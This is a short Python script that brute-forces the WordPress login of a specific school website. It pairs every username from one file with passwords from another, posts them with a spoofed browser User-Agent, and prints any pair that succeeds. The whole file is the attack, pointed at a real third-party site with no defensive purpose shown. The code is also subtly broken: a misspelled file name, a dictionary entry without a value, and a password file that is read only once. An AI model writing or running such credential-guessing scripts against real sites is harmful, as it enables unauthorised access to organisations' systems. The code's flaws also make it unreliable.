import requests

session = requests.Session()
session.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
})

login_url = "https://school45-tmn.ru/wp-login.php"


logins = open('ogins.txt')
passwords = open('passwords.txt')
for i, login in enumerate(logins.readlines()):
    for password in passwords.readlines():
        payload = {
            "log": login,
            "pwd": password,
            "wp-submit": "Войти",
            "testcookie"
        }
        response = session.post(login_url, data=payload)

        if "authorizationError" in response.text:
            print("Ошибка авторизации: неверный логин или пароль")
        else:
            print("Авторизация успешна!")
            print(f'login: {login}, password: {password}')
